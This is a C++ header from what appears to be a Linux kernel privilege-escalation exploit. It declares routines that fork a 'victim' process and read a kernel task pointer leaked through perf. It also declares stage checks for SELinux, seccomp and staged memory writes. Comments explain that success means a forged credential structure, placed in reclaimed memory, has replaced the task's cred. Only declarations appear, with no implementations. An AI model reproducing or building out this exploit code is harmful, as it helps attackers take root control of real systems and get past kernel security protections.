#ifndef LSPRIVILEGE_VICTIM_PROCESS_HPP
#define LSPRIVILEGE_VICTIM_PROCESS_HPP

#include "common.h"
#include "session/victim_context.hpp"

#include <optional>

namespace lsprivilege::session::victim {
    /* Verification contexts handed to retry_write_stage callbacks. */
    struct w2_stage_context {
        VictimContext &pipes;
        /* 98260 landed-probe: the fake cred is the reclaimed node itself, so
         * a landed task->cred swap shows up as a uid different from the one
         * probed before the first write (pointer-fragment garbage, never a
         * known constant). */
        uint32_t baseline_uid = 0;
    };

    struct w3_stage_context {
        VictimContext &pipes;
        int32_t leaf_to_target8; /* 1: leaf write lands on [target+8], 0: [target] */
    };

    /* Fork the victim and read back the task pointer perf leaked. Returns
     * nullopt when the fork/pipe setup failed (retryable). */
    struct VictimSpawn {
        pid_t pid;
        uintptr_t task;
    };

    std::optional<VictimSpawn> spawn_victim(VictimContext &p);

    /* Stage verification callbacks. */
    int32_t verify_selinux_stage(void *context);

    int32_t verify_w2_stage(void *context);

    /* Probe the child once and record the pre-write uid. */
    int32_t capture_w2_baseline(void *context);

    /* 98260: success = uid differs from baseline (fake cred landed). */
    int32_t verify_w2_landed_stage(void *context);

    int32_t verify_seccomp_probe_stage(void *context);

    int32_t verify_leaf_dir_stage(void *context);
} // namespace lsprivilege::session::victim

#endif
